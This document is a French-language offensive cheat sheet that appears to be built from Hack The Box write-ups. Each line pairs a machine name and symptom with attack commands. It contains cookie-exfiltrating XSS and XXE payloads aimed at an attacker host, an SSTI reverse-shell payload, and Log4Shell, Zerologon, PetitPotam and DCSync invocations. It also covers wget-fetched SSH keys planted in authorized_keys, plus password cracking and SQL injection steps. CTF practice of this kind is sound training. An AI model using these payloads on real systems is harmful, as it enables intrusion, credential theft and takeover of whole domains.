- **BloodHound legacy/Kerberos** : Ghost, Haze, Mist → exceptions `getKerberosTGS` ou échec du collecteur Rust → basculer sur `bloodhound.py` legacy ou la branche `bloodhound-ce`, vérifier KDC/horodatage avant de réessayer.
- **Password spray** : Freelancer, Haze → aucun chemin direct dans le graphe → extraire la liste de comptes de BloodHound et lancer un spray, puis marquer les comptes compromis comme owned.
- **Wordlist ciblée** : Phantom → hash du compte privilégié résistant au wordlist générique → construire une liste courte à partir du nom d'entreprise avec mutations année/caractère spécial, puis `hashcat -m <MODE> hash.txt wordlist.txt`.
- **Hashcat et modes** : Gavel, Heal, Health, Heist, Jeeves, JobTwo, MagicGardens, Media, MetaTwo, Pikaboo → `Hash-mode was not specified` ou plusieurs modes détectés → identifier le format (`hashcat --example-hashes`), préciser `-m <MODE>` ; Pikaboo : repérer le marqueur de table de hachage puis le SHA1 salé en base64.
- **John et clés SSH** : Ghoul, Moderators, OpenAdmin → clé privée chiffrée ou hash de clé → `john key.hash` / `/opt/john/run/john key.hash` ; tester les emplacements par défaut `~/.ssh/id_*` avant de chercher ailleurs.
- **Bruteforce OpenSSL** : Ghoul, Hawk → fichier identifié comme `openssl enc'd data with salted password, base64 encoded` → `python openssl-bruteforce/brute.py /usr/share/wordlists/rockyou.txt ciphers.txt <FILE>.enc`.
- **Hashes d'archives/coffres** : Jail, Jeeves, Node → archive ZIP/RAR ou coffre KeePass → `zip2john`/`rar2john`/`keepass2john <FILE> > hash.txt` puis `hashcat -m <MODE> hash.txt rockyou.txt` ; Node : reproduire l'appel `base64 -w0` observé sur le fichier sauvegardé.
- **Extension de hash** : Intense → jeton signé par un hash de longueur connue → `hash_extender -d <DATA> -s <HASH> -l <LEN> -a <APPEND> -f sha256 --out-data-format=base64`, puis réinjecter le résultat encodé.
- **JWT alg none** : Luke → endpoint exigeant un jeton JWT → tester un jeton `alg: none` ; si le serveur le refuse, chercher la clé dans le code ou casser le jeton hors ligne.
- **JWT faible ou clé exposée** : Instant, Json, Oz, Player → jeton signé ou secret codé en dur → décoder le JWT, `/opt/JohnTheRipper/run/john jwt.john`, puis remplacer l'en-tête Bearer par le nouveau jeton ; Player : générer le jeton Firebase localement et l'échanger via le gestionnaire de cookies.
- **Cookie Flask** : IClean, Intuition, Lazy, Noter → trois segments base64 séparés par des points, mais JWT.io invalide → `flask-unsign --decode <COOKIE>`, retrouver le secret dans le code, recalculer puis remplacer la valeur dans DevTools.
- **Cookie MD5** : IClean → valeur hexadécimale de 32 caractères → tester `echo -n <VALEUR> | md5sum` et comparer au hash observé avant de forger une session.
- **Cookie chiffré / IV** : Headless, Overflow → valeur différente à chaque connexion et 401 dès qu'un caractère est retiré → suspecter IV aléatoire : modifier un bloc à la fois, conserver la longueur exacte, puis observer le changement d'identité.
- **sqlmap et anti-CSRF** : Intentions, MonitorsThree, Overflow → sqlmap signale `XSRF-TOKEN` ou un paramètre `token` → `--csrf-token=<PARAM>` ou `--drop-set-cookie`, et partir d'une requête propre copiée via « Copy to file » dans Burp.
- **UNION manuelle** : GoodGames, Jarvis, Pandora, Phoenix → champ vulnérable mais colonnes inconnues → `ORDER BY n` jusqu'à l'erreur puis `UNION SELECT 1,2,3,4` ; lire la position des chiffres dans la page.
- **Injection SQL automatisée** : Help, Intentions, MetaTwo, Monitored, MonitorsThree, Multimaster, Pandora, Phoenix → `sqlmap identified the following injection point(s)` → `sqlmap -r req.txt --batch --dbs`, reprendre la session sauvegardée pour les requêtes longues.
- **Contournement de filtre SQL** : Intentions, Jarvis, Perfection → requête cassée par WAF ou regex alphanumérique → réparer la syntaxe autour du marqueur d'injection et insérer un saut de ligne (`%0a`) pour franchir la validation.
- **SQLi vers exécution** : Holiday, Monitors, Planning → injection confirmée puis besoin de code → enchaîner lecture de fichiers/`--os-shell`, déclencheur dans Burp Repeater et vérification du hit sur le serveur HTTP local.
- **Injection Cypher** : OnlyForYou → Neo4J derrière l'application → injecter dans la requête Cypher pour changer de principal, puis abuser de la règle sudo pip pour élévation de privilèges.
- **Injection NoSQL / Mongo** : Mango, NodeBlog → formulaire d'authentification JSON → opérateurs `$ne`/`$regex` pour bypasser le login, puis dump via un cookie JSON urlencodé ; Mango : requêter Mongo depuis Python puis écrire une clé SSH dans `~/.ssh/authorized_keys`.
- **LFI de base** : ForwardSlash, FriendZone, Helpline, Inception, Kotarak, Lantern, Nineveh, Patents, PikaTwoo → paramètre de fichier → `../../etc/passwd` et `php://filter/convert.base64-encode/resource=<FILE>` ; FriendZone : déposer le webshell sur le partage SMB puis l'inclure.
- **LFI + phpinfo** : Kotarak, Nineveh → page phpinfo accessible → inclure phpinfo via LFI puis détourner le fichier de session/temporaire pour obtenir RCE.
- **Fuite de source PHP** : ForwardSlash → le leak PHP est filtré → utiliser `php://filter` comme entité XML et double-encoder si l'URL perd ses espaces au premier décodage.
- **XXE externe** : Fulcrum, Helpline, MetaTwo, Patents, Pollution → corps XML accepté → entité externe puis DTD distant (`<!ENTITY % dtd SYSTEM "http://<HOST>/x.dtd">`) et exfiltration en base64 vers un listener.
- **XXE vers SSRF** : Fulcrum, Forge → requête XML ou URL distante acceptée → faire ressortir la réponse interne encodée dans un paramètre vers le serveur local ; Forge : upload par URL pointant vers `ftp://...@localhost/.ssh/&remote=1` (<REDACTED>) pour écriture dans le dossier SSH.
- **XXE dans un document** : Patents → formulaire acceptant un `.docx` → décompresser le document, injecter l'entité dans le XML interne, téléverser et lire les erreurs dans les logs serveur.
- **SSRF gopher** : Jarmis, Overgraph → paramètre d'URL trop permissif → `gopher://<HOST>:<PORT>/_` vers services internes, déboguer en Python et comparer l'empreinte JARM (hash flou) pour identifier le service.
- **Exfiltration par XSS** : Guardian, Headless, Holiday, Intuition, MagicGardens → XSS stocké dans un champ affiché → `<img src="http://<HOST>/exfil?...">` avec `document.cookie` concaténé, ou `fetch(...)` si le CSP le permet ; récupérer la session dans les logs du serveur local.
- **XSS vers RCE** : Guardian, Holiday, PermX → session d'administrateur volée → rejouer la requête d'upload ou d'administration avec cette session pour déposer un webshell.
- **SSTI polyglot** : FormulaX, Gobox, GoodGames, HackNet, Late, Nunchucks, Oz → moteur Python/Node identifié → tester `${7*7}` et `{{7*7}}`, automatiser les payloads avec un script Python et extraire le résultat par regex dans la page (Gobox).
- **SSTI vers exécution** : Gobox, GoodGames, Late, Nunchucks, Oz → template évalué → `child_process.execSync('<CMD>')` ou équivalent Python, écrire sa clé dans `~/.ssh/authorized_keys`, puis `ssh -i <KEY> <USER>@<HOST>`.
- **SSTI via image** : Late → champ d'image acceptant du texte → placer la syntaxe de template dans le fichier puis essayer les trois payloads connus de RCE du moteur.
- **Token + session séparés** : FormulaX → réponse de login pose un cookie et renvoie un token en JSON → décoder le JWT, constater le HttpOnly, puis viser l'intégration Git (CVE-2022-25860, injection d'arguments dans simple-git).
- **Injection de commande filtrée** : Haircut, Imagery, Mischief, Netmon → paramètre traité par le shell → tester chaque caractère filtré, contourner un mot interdit par wildcard (`cred*ntials`), puis téléverser un shell avec les seuls caractères autorisés ; Imagery : ajuster le payload jusqu'à l'exécution puis abuser du shell configuré de SSH.
- **RCE via Markdown** : Noter, OnlyForYou → markdown ou rendu de texte interprété → injecter la charge de rendu connue pour exécuter une commande ; vérifier le comportement avec un webshell minimal.
- **Upload PUT WebDAV** : Granny, Media → méthode PUT acceptée → `curl -X PUT -T shell.txt http://<HOST>/shell.txt`, puis inclure le fichier via LFI s'il n'est pas exécuté directement.
- **Upload de webshell** : Lock, Magic, Networked, October, Passage, Pit → formulaire d'upload accessible → tester extensions `.php/.phtml`, types MIME et dossiers accessibles ; Passage : avatar, Pit : chemin public connu ; Networked : déposer le shell puis le requêter directement.
- **Filtre d'upload contourné** : Lantern, Magic, October, Pit → extension ou chemin bloqué → retirer uniquement les backslashes pour traverse (`../`) dans Lantern, tester double extension et `.htaccess` ; October : appliquer l'upload filter bypass documenté.
- **Webshell vers PTY** : Granny, Ophiuchi, Pit, Popcorn → webshell avec paramètre `cmd` → `curl 'http://<HOST>/shell.php?cmd=<CMD>'`, puis servir un script avec un serveur Python et l'exécuter ; Ophiuchi : écoute `sudo nc -lnvp 443` pour la reverse shell.
- **CVE d'upload authentifié** : Help, Jerry, Love, Nocturnal → version/identifiants connus → `searchsploit` puis exploit (HelpdeskZ 1.0.2, Voting System 1.0, Tomcat manager WAR pour Jerry, SPIP CVE-2023-46818 pour Nocturnal).
- **CVE applicatives** : Horizontall, Hospital, Interface, Jab, LinkVortex → version lisible dans une page ou un README → récupérer le PoC : STRAPI 19609/18818, GameOver(lay) 35001, dompdf CVE-2022-28368 (police servie par serveur Python non-PHP), Openfire CVE-2023-32315, `$CHECK_CONTENT` ; `python3 cve-2019-18818.py <USER> http://<HOST> <PAYLOAD>`.
- **Dépassement de tampon** : Frolic, Grandpa, Hancliffe, Intense, Jail, LaCasaDePapel, MagicGardens, Node, October, Optimum, PlayerTwo → segfault ou champ de taille fixe (28, 40, 50, 200, 256, 1024 octets) → mesurer l'offset (`pattern_create`) puis écrire le payload ; PlayerTwo : déboguer le heap avec `pwntools` fork `dev3`.
- **ROP / DEP** : Frolic, Jail, October → DEP désactivé ou NX → `python exploit.py rop` ; construire `[JUNK] + SYSTEM + EXIT + "/bin/sh"` et vérifier l'adresse de retour exacte.
- **IIS 6 WebDAV** : Grandpa → IIS 6.0 bannière → `python iis6-webdav-exploit.py`, avec `/opt/Windows-Exploit-Suggester/windows-exploit-suggester.py` pour confirmer le patch manquant.
- **Samba / distcc** : Lame → Samba 3.0.x et service distcc → exécuter le PoC Python de l'overflow `send_mailslot`, puis exploiter distcc pour élévation de privilèges.
- **Font Driver overflow** : Optimum → service d'impression exposé → `python3 Exploit.py <RHOST> <RPORT> <COMMAND>` (Font Driver Buffer Overflow).
- **Auth bypass OpenBSD** : OpenKeyS → POST de login modifiable → ajouter le cookie suspect, CVE-2019-19521 / openbsd-authroot, puis lire le fichier contenant utilisateur, algorithme, séquence, graine et résultat suivant.
- **Auth bypass Nuxeo** : Hancliffe → CVE-2018-16341 → `python unified_remote_rce.py <HOST> <HTTP_HOST> <PAYLOAD>`, surveiller le téléchargement du payload sur le serveur local ; le buffer fait 50 octets dont 30 de débordement.
- **ExifTool RCE** : Investigation, Meta, Office, Overflow → version 12.37 ou inférieure à 12.38 → `python3 exploit-CVE-2021-22204.py -c <CMD>` ou `-s <HOST> <PORT>` ; Office : combiner avec CVE-2023-2255.
- **Lecture de fichier par image** : Pilgrimage → traitement d'images côté serveur → `python CVE-2022-44268.py` pour générer l'image malveillante, la téléverser puis relire le chunk tEXt de l'image retournée.
- **Obfuscation de chaînes** : Hackback → chaînes posées par index avec clé de 4 octets → `strings <BINARY>` au début du binaire, reconstruire les valeurs, puis `UPLOAD nc64.exe nc.exe` et `proxychains` pour le pivot.
- **Protocole custom** : Irked → service acceptant des commandes préfixées → envoyer `AB;<PAYLOAD>\n`, avec `wget`/`chmod` sur une charge hébergée, puis réimplémenter en Python.
- **Désérialisation** : HackNet, Laser, Monitors, Outbound → cookie ou flux sérialisé → pickled payload base64 écrivant une clé SSH, `ysoserial` pour Java, ou objet PHP du CVE-2025-49113 (Roundcube).
- **Java / ysoserial** : LogForge, Monitors → panneau Java ou paramètre signé → télécharger `ysoserial`, `--upayload=VALUE` en base64, puis déclencher via le formulaire ; LogForge : héberger le gadget avec JNDI-Exploit-Kit et uploader un WAR en deux temps.
- **JNDI / Log4Shell** : LogForge → champ journalisé → `java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C <CMD> -A <HOST>`, déclencher la requête, récupérer le shell et vérifier la taille du fichier avec `ls -al <FILE> | awk '{print $5}'`.
- **OAuth** : Oouch → endpoint `/oauth/token` accessible → `curl http://<HOST>:8000/oauth/token/`, puis exploiter le script uwsgi en transférant les fichiers encodés en base64.
- **Solr Velocity** : Laser → Solr avec template Velocity activé → CVE-2019-17558 pour exécution, puis `socat tcp-listen:22,reuseaddr,fork tcp:<HOST_INTERNE>:22` pour rejoindre SSH.
- **Cacti** : MonitorsThree, MonitorsTwo → Cacti 1.2.22 → CVE-2022-46169 (injection de commande), déposer le payload via upload, puis lire `/var/lib/docker/overlay2/l/` pour retrouver les chemins dans le conteneur.
- **Grafana** : Planning → CVE-2024-9264 post-auth → `git clone https://github.com/nollium/CVE-2024-9264`, exploiter la lecture de fichiers/RCE, puis `netexec ssh <HOST>`.
- **Roundcube** : Outbound → version 1.6.10 → `git clone https://github.com/hakaioffsec/CVE-2025-49113-exploit.git`, envoyer le payload PHP de désérialisation en post-auth.
- **Zerologon** : Multimaster → contrôleur de domaine vulnerable → `python3 /opt/CVE-2020-1472/cve-2020-1472-exploit.py <NETBIOS> <HOST>`, puis réinitialiser le mot de passe machine.
- **PetitPotam** : Mist → aucun contrôle sortant visible dans BloodHound → `proxychains python /opt/PetitPotam/PetitPotam.py`, puis forcer l'authentification NTLM vers l'hôte contrôlé.
- **Kerberoasting** : Mirage, Object, Phantom → SPN positionné sur un compte → `hashcat kerberoast.txt rockyou.txt` ; Mirage : relais `socat -v TCP-LISTEN:135,fork,reuseaddr TCP:<HOST>:9999` ; Object : fournir l'objet d'identifiants, hash non cassable.
- **Responder / NTLMv2** : Intelligence, LustrousTwo, Mailing, Media → référence externe ou partage capable d'authentifier → `sudo responder -I tun0` puis `hashcat -m <MODE> <HASH> rockyou.txt`.
- **Outlook CVE** : Mailing → client Outlook vulnérable → `python CVE-2024-21413.py` puis capturer le Net-NTLMv2 avec Responder.
- **Privesc Linux** : Lightweight, Manage, Office, OnlyForYou, Paper → noyau/sudo anciens ou règles sudo lisibles → CVE-2021-3156, script CVE-2021-3650, sudo pip, `sudo scp`/`rsync` avec agent forwarding ; Obscurity : déposer une bibliothèque Python dans le dossier du script pour détourner un import.
- **Capabilities** : Lightweight → bins inhabituels → `getcap -r / 2>/dev/null`, puis utiliser `openssl` ou `tcpdump` avec capacité pour lire des fichiers protégés.
- **Repos Git exposés** : FormulaX, Format, Guardian, Laboratory, Lock, OpenSource → `.git` ou URL d'API Git accessible → `git clone http://<REDACTED>@<HOST>:<PORT>/<REPO>.git` (jamais de creds en clair), CVE-2020-10977 via référence d'image Markdown en traversal ; Format : scinder l'URL par regex en `hôte:port` et `chemin` ; OpenSource : logs `git-remote-http` et upload de route via Burp.
- **git-dumper** : Gavel → `/.git` accessible → `git-dumper http://<HOST>/.git src/`, puis croiser les identifiants DB avec l'injection SQL déjà trouvée.
- **Écriture de clé SSH** : Hawk, Inception, Jail, Lock, Pit → shell limité ou Python → `wget -O ~/.ssh/authorized_keys http://<HOST>/id_rsa.pub` ou `echo "<REDACTED>" | tee ~/.ssh/authorized_keys`, puis `proxychains ssh <USER>@localhost`.
- **Tunnels et proxy** : Fulcrum, Infiltrator, Mailroom, Monitors → port interne (5985, API locale) injoignable → uploader Chisel sur WEB01 puis créer un second tunnel, `-L` SSH + `proxychains curl localhost:<PORT>/api/users`.
- **Relais socat** : Laser, Mirage, OneTwoSeven → service lié à loopback ou shell SSH bloqué → `socat -v TCP-LISTEN:<PORT>,fork,reuseaddr TCP:<HOST>:<PORT>` ; OneTwoSeven : utiliser un canal forward SSH même si le shell est refusé.
- **Forward shell** : Inception, Mentor, Oouch → reverse shell impossible (container pauvre) → forward shell en requêtes HTTP, upload d'un one-liner Python servi depuis l'hôte, transfert par base64.
- **pspy / cron** : Jupiter, OnlyForYou → processus exécutés à intervalles réguliers → servir un script `pspy` avec un serveur Python, l'uploader et surveiller les commandes ; OnlyForYou : cron remet le dépôt privé, agir avant le reset.
- **Containerd / Docker** : Guardian, Hospital, Manage, Mist, MonitorsTwo → accès à containerd ou `/var/run/docker.sock` → vérifier les droits, utiliser les chemins `/var/lib/docker/overlay2/l/` pour lire les fichiers du conteneur ; Mist : port 8080 déjà pris par Burp, changer le port du Docker BloodHound.
- **VM ou conteneur** : Hospital → indices d'hôte Windows sans trace Docker → trancher VM vs conteneur avant de choisir l'exploit GameOver(lay).
- **WinRM / PowerShell** : Omni → sorties `OutputStreamResult` et `ErrorStreamResult` → exécuter les commandes via WinRM et lire les flux pour énumérer volumes et répertoires.
- **Jeton composé** : Ouija → identifiant, SHA256 de clé inconnue concaténée, résultat hex → convertir l'identifiant en hex puis en base64 pour forger le jeton ; `python exploit.py /tmp/<REDACTED>` puis viser `~/.ssh/authorized_keys`.
- **Secret dérivé de l'IP** : OneTwoSeven → indice sur l'adresse source → `md5sum` de l'IP tronqué à 8 caractères → tester la valeur sur crackstation, sans réutiliser la valeur réelle dans les notes.
- **Repo public temporaire** : OnlyForYou, OpenSource → dépôt Gogs/Gitea remis privé par une tâche planifiée → passer le repo en public et exécuter la charge avant la remise à zéro.
- **Padding oracle** : Instant, Ouija, Perspective → jeton opaque régénéré ou signé côté serveur → `--upayload=VALUE` sur un LosFormatter, exploiter l'oracle pour forger le jeton puis injecter une commande ; Perspective : contourner le JS client avec Burp Repeater.
- **Cookie JSON/base64** : Json, Lazy, NodeBlog → cookie dont le décodage base64 donne du JSON → modifier le champ de rôle et réinjecter ; Lazy : générer le nouveau cookie avec l'outil du site puis remplacer la valeur dans DevTools.
- **SSTI Go / AWS** : Gobox → résultat de template dans une page liée à AWS → regex sur la réponse HTTP pour extraire la sortie, puis CLI AWS pour escalader jusqu'au compte privilégié.
- **Wget ancien** : Kotarak → `wget < 1.18` appelé par l'application → CVE-2016-4971 : servir l'exploit sur le port 80 et laisser wget écraser le fichier cible.
- **phpLiteAdmin** : Nineveh → panneau d'administration SQLite exposé → créer une base dont le nom devient un fichier PHP, puis inclure ce fichier pour RCE.
- **SPIP** : Nocturnal → CVE-2023-46818 (injection de code PHP) et CVE-2024-53720 (SSRF) → `python cve-2023-46818.py <URL> <USER> <PASS>` ; le script écrit un webshell puis entre en interaction.
- **Versions et PoC récents** : Giveback, Jewel, Keeper, Knife, LinkVortex, Nibbles → version ou README lisible → chercher le PoC adapté (`uv run CVE-2024-5932-rce.py`, git clone du CVE, CVE-2015-6967 pour Nibbles) ; Giveback : nommer les pods `<deployment>-<replicaset-hash>-<pod-hash>` ; Keeper : préférer l'exploit DotNet aux portages Python.
- **LDAP RCE** : Outdated → CVE-2022-29130 sans PoC public → générer une charge de plus de 4096 octets pour contourner la protection d'inactivité, la servir avec `python3 -m http.server` puis l'uploader via Burp Repeater.
- **Secrets dans le code et la BD** : FormulaX, Gavel, Instant, Json, MagicGardens, OnlyForYou → hash ou jeton codé en dur, dans un dépôt ou une colonne → extraire la valeur, la tester avec hashcat, puis se connecter avec les identifiants récupérés (valeurs remplacées par `<REDACTED>` dans les notes).
- **Preuve hors bande** : Fulcrum, Gavel, MagicGardens, Pollution → exécution aveugle, aucune sortie dans la réponse → déclencher `ping <HOST>` ou un GET vers le listener, puis exfiltrer le résultat en paramètre pour confirmer avant d'envoyer le shell.
- **Application non initialisée** : Forgotten, Heal → endpoint qui renvoie 401 ou page d'installation → initialiser l'instance avec des droits de super-administrateur puis uploader un module pour obtenir RCE ; Heal : distinguer 401 (mauvais identifiants) et 200 + JWT (succès).
- **Redis** : Postman, Ready — port 6379 exposé ou SSRF avec CRLF vers le service local → tester le module Metasploit Redis RCE puis écrire une clé SSH via `redis-cli CONFIG SET dir <REDACTED>`.
- **Upload piloté** : Pov, Quick — formulaire d’import ou paramètre XSL → héberger le fichier avec `python3 -m http.server`, l’uploader, puis injecter une variable XSL qui récupère la clé publique (`curl --http3 <REDACTED>`).
- **Désérialisation Ruby** : Precious — paramètre acceptant du YAML → injecter un objet YAML destructeur (`ruby -ryaml -e '<PAYLOAD>'`) plutôt que de tester des injections SQL classiques.
- **Reconnaissance** : Pressed, Ransom — seuls SSH/HTTP ressortent au scan initial → `nmap -p- --min-rate 10000 <REDACTED>` puis `nmap -sC -sV -p <PORTS> <REDACTED>`, et envelopper le webshell dans une fonction `curl` pour l’exploiter.
- **Infrastructure as code** : Previous — diff Terraform montrant un fichier d’exemple remplacé → lire `docker-compose.yml` et le plan, puis viser le chemin de cron généré (`/etc/cron.d/<REDACTED>`).
- **Hash injecté** : Previse, Proper — paramètre MD5 renvoyé dans la réponse → intercepter la réponse dans Burp, utiliser `sqlmap --eval` pour recalculer le hash et casser le hash extrait avec `hashcat <REDACTED>.hash`.
- **JWT/JWE et coffre** : Principal, Puppy — jeton chiffré ou coffre KeePass récupéré → forger manuellement le JWT en base64 avec signature vide, tester la clé de chiffrement en SSH, puis `hashcat <REDACTED>.kdbx.hash`.
- **Fingerprint** : Querier, Reel2 — peu de ports visibles → lancer `nmap -p-` puis `nmap -sC -sV -p <PORTS> <REDACTED>` pour identifier la pile Apache/PHP avant de choisir l’exploit.
- **SQLi aveugle** : Rabbit — vue admin accessible avec un rôle client → confirmer l’injection avec `sqlmap -r <REDACTED>`, puis livrer le payload Windows via `certutil` et `nc.exe`.
- **SSTI Grav** : Race — Grav ≤ 1.7.45 détecté → exploiter CVE-2024-28116, cloner le thème Aerial et injecter une expression template dans le paramètre vulnérable.
- **Buffer overflow** : Rainbow, Reaper — crash sur entrée longue ou buffer base64 → réduire le remplissage à 656 octets, marquer 8 octets de délimitation puis retrouver l’offset sous `x64dbg` (SEH/egghunter).
- **Pivot conteneur** : RainyDay, Rebound — conteneur Alpine Python ou trace BloodHound-CE sur `enumerateMemberships` → monter Chisel en SOCKS local (`proxychains curl <REDACTED>`) et corriger la collecte `bloodhound-ce-python`.
- **XXE et capture** : RE — entité XML exterre acceptée et archive uploadée → déclarer `<!ENTITY % xxe SYSTEM "<REDACTED>">`, déclencher le téléchargement puis capturer l’authentification avec Responder.
- **Injection de session/XML** : RedCross, RedPanda — cookie éditable ou fichier XML contrôlé → modifier le cookie dans Firefox, confirmer avec `sqlmap`, ou ajouter une entité XXE pour lire un fichier avec les droits du processus.
- **Upload et registre** : Reddish, Registry — Node-RED accepte un upload ou un registre Docker interne est exposé → uploader un `socat` statique et ouvrir un tunnel SSH inverse, puis `docker pull <REDACTED>` et `ssh-add`.
- **AD et ZeroLogon** : Redelegate, RetroTwo — délégation contrainte ou DC vulnérable → marquer le nœud owned dans BloodHound CE, exécuter `cve-2020-1472-exploit.py` et `hashcat <REDACTED>.accdb.hash`.
- **Payload hébergé** : Reel, RegistryTwo — pièce jointe RTF ou jeton de registre → CVE-2017-0199 avec HTA servi localement ; demander un jeton avec scope `repository:<REDACTED>:pull,push` puis énumérer le catalogue.
- **Services inattendus** : Remote, Reset — CMS avec RCE connue ou ports 512-514 ouverts → exécuter l’exploit CMS avant de tenter un webshell, et tester les relations de confiance rlogin/rsh.
- **Service non identifié** : Resolute, Return — nmap signale un service inconnu → lire l’empreinte renvoyée et lancer `nmap -sV --version-intensive <REDACTED>` avant de choisir un exploit.
- **Restriction d’upload** : Resource, Response — seuls les ZIP passent ou un endpoint renvoie le digest d’un cookie → jouer le certificat SSH et envoyer une URL comme cookie avec traversée pour récupérer un dump mémoire à analyser sous GDB.
- **BOF par fichier** : Retired — l’upload d’une licence fait crasher le service → mesurer l’offset de débordement puis injecter le payload directement dans le fichier de licence.
- **Impacket et collecte AD** : Retro, RustyKey — traceback SMB Impacket ou collecte AD incomplète → vérifier la version SMB, lancer `bloodhound-python` puis `hashcat <REDACTED>.hash`.
- **Traversée et debug** : Rope, RopeTwo — traversée de chemin avec logs sudo ou structure lue au-delà du buffer → lire `/var/log/auth.log` via le binaire autorisé, puis utiliser un script GDB Python pour lire 0x20 octets après le buffer.
- **Sudo vulnérable** : RouterSpace — sudo ancient et filtrage IPv4 uniquement → CVE-2021-3156 via IPv6 puis ajout de clé dans `authorized_keys`.
- **TeamCity** : Runner — version < 2023.05.4 → abuse du contournement d’auth pour RCE, création de jeton via l’API, cassage du hash bcrypt et récupération du nom de compte SSH.
- **Énumération faible** : Safe, Sneaky — port inconnu sur 1337 ou community SNMP triviale → tester les community strings, vérifier l’ASLR désactivé et lancer `hashcat <REDACTED>.kdbx.hash`.
- **SSTI à reverse shell** : Sandworm, Sightless — template Jinja évalué ou sqlpad < 6.10.1 → `{{ namespace.__init__.__globals__.os.popen('<PAYLOAD_BASE64>').read() }}` avec reverse shell encodé.
- **SSRF et Gopher** : Sau, Travel — Request-Baskets vulnérable ou paramètre URL → CVE-2023-27163 avec payload base64, puis générer des liens Gopher vers Redis/MySQL avec `curl <REDACTED>`.
- **DCSync** : Sauna, Sizzle — hash NetNTLMv2 capturé sur un partage → exécuter `mimikatz lsadump::dcsync` ou passer le hash avec Chisel et `netexec`.
- **Format de hash** : Scanned, Undetected — chaîne mêlant hash, date et identifiant → isoler le hash, retirer les échappements et lancer `hashcat -m 1800 <REDACTED>.hash`.
- **RCE par version** : Scavenger, SolidState — Exim vulnérable ou Apache James 2.3.2 → CVE-2019-10149 via `curl`, puis script Python multi-payload contre le port d’admin James.
- **Kerberoasting** : Scepter, Search — hash récupéré puis données BloodHound → marquer owned, lister les comptes kerberoastables et `hashcat -m 13100 <REDACTED>.hash`.
- **Session sensible** : Schooled, Validation — JavaScript qui exfiltre le cookie ou cookie régénéré au changement d’identité → injecter un GET vers serveur local et comparer les sessions avant/après.
- **Corpus sans indice** : Scrambled, Writeup — write-up condensé sans signal exploitable → repartir du pipeline `nmap -p- --min-rate 10000 <REDACTED>` puis `ffuf -u <REDACTED>/FUZZ -w common.txt`.
- **Générateur de payload** : ScriptKiddie, Worker — msfvenom APK ou interface Git web → exploiter l’injection de commande du template APK, créer une branche puis uploader le webshell via l’UI.
- **Clé SSH persistante** : Sea, Seal — injection HTML sans callback ou RCE disponible → utiliser une URL unique par test, héberger la clé publique puis l’écrire dans `authorized_keys`.
- **Secret JWT** : Secret, Sekhmet — JWT signé ou cookie base64 → valider le secret avec PyJWT, puis décoder/re-encoder le cookie en base64 pour contourner le filtre.
- **Privesc et proxy** : Sendai, Sense — privilèges d’emprunt d’identité ou pfSense authentifié → Potato exploit ; faire passer `exploit/unix/http/pfsense_graph_injection_exec` par Burp pour TLS.
- **Ports Windows** : ServMon, Shocker — grand nombre de ports Windows ou SSH sur 2222 → `nmap -p-` complet puis cibler les services non standard avant l’élévation.
- **CMS overwrite** : Seventeen, SwagShop — installer Roundcube ou boutique Magento → CVE-2020-12641 + CVE-2020-12640, script d’ajout de compte admin puis injection d’objet PHP.
- **Redis et SQLi** : Shared — Redis accessible et injection SQL lente → CVE-2022-0543 (LUA sandbox bypass) pour écrire une clé, puis fixer technique et colonnes dans sqlmap pour accélérer.
- **Désérialisation .NET/PHP** : Sharp, Vessel — message .NET qui échoue à désérialiser ou commentaire PHP base64 → générer le payload sérialisé encodé, puis décoder le blob en objet PHP.
- **Relais d’identité** : Shibboleth, Shibuya — hash IPMI préfixé ou hash NTLM inutilisable en SSH → `hashcat -m 7300 <REDACTED>.hash` puis `socat -v TCP-LISTEN:135,fork,reuseaddr TCP:<REDACTED>:<PORT>`.
- **NoSQLi** : Shoppy, Stocker — formulaire qui renvoie une redirection ou session inchangée après authentification → injecter une condition booléenne dans le champ puis ouvrir le panneau admin.
- **Wildcards SUID** : Shrek, Sunday — fichiers contenant des mots base64 ou `sudo wget` autorisé → décoder les mots, abuser du wildcard SUID et confirmer avec `sudo -l`.
- **Upload de webshell** : Silo, Wall — page IIS par défaut avec upload ou Centreon vulnérable → déposer un webshell, ajouter le cookie de session et contourner le WAF avec `${IFS}`.
- **Admin et API** : Sink, Watcher — cookie admin modifiable ou SQLi Zabbix → rejouer la requête avec le cookie `<REDACTED>` ; CVE-2024-22120 permet de récupérer la clé API puis le RCE.
- **Relais NTLM** : Signed, VulnCicada — authentification NTLM capturée ou AD vulnérable → capturer avec Responder puis `certipy relay` et `proxychains netexec smb <REDACTED>`.
- **Jetons cloud** : Skyfall, Unobtainium — MinIO CVE-2023-28432/28434 ou secret de service Kubernetes → interroger l’endpoint d’info, lister les secrets et réutiliser le jeton pour SSH ou kubectl.
- **NFS** : Slonik, Squashed — RPC/NFS exposés → monter le partage, écrire une clé dans le répertoire SSH cible (`chmod 700 <REDACTED>/.ssh`) et lire le fichier d’autorisation X11.
- **Service local** : Smasher, Smasher2 — service sur 1337 derrière socat ou upload avec session → traversée Tiny Web Server, BOF du checker, puis inclure cookie et clé encodée base64.
- **Binaire packagé** : Snapped, Socket — en-tête base64 changeant ou binaires PyInstaller → cloner le PoC avec sa bibliothèque de payloads, puis `pyinstxtractor` et décompilation du bytecode.
- **SNMP et upload Python** : Sneaky, SneakyMailer — community publique ou formulaire `setup.py` → énumérer les community strings, viser le BOF sans ASLR, puis `python setup.py sdist upload` avec webshell.
- **Dir et UDP** : Sniper, Teacher — interface web sans chemins connus ou services UDP → `gobuster dir -u <REDACTED> -w <WORDLIST>` puis `nmap -sU -p- <REDACTED>`.
- **Dépôt exposé** : Snoopy, UpDown — `.git` accessible ou dépôt dans `/dev/shm` → `git-dumper <REDACTED> <OUT>`, CVE-2023-20052, puis chaîne de filtres PHP pour LFI→RCE.
- **SQLi lente** : Soccer, Usage — injection time-based ou POST légitime récupéré dans Burp → `sqlmap --level=5 --risk=3 -r <REDACTED>` puis `hashcat <REDACTED>.hash`.
- **Plugins et OGNL** : SolarLab, Strutted — OpenFire/ReportLab ou upload Struts → CVE-2023-32315/33733 et CVE-2024-53677, en respectant la casse du paramètre `upload`.
- **CrushFTP et WordPress** : soulmate, Spectra, Tenet — CVE CrushFTP ou site WordPress → CVE-2025-31161/54309, `wpscan --url <REDACTED> -e ap,t,tt,u`, puis reverse shell via webshell.
- **Cookie injectable** : Spider — cookie qui n’est pas un JWT et WAF SSTI → sqlmap avec `-p Cookie` et marqueur `*`, puis contournement SSTI après le message d’erreur précis.
- **Contrôle d’accès maison** : Spooktrol, Stacked — cookie validé par une opération arithmétique ou XSS dans Referer avec Docker socket monté → forger une requête PUT d’upload, puis tester le XSS et le socket Docker.
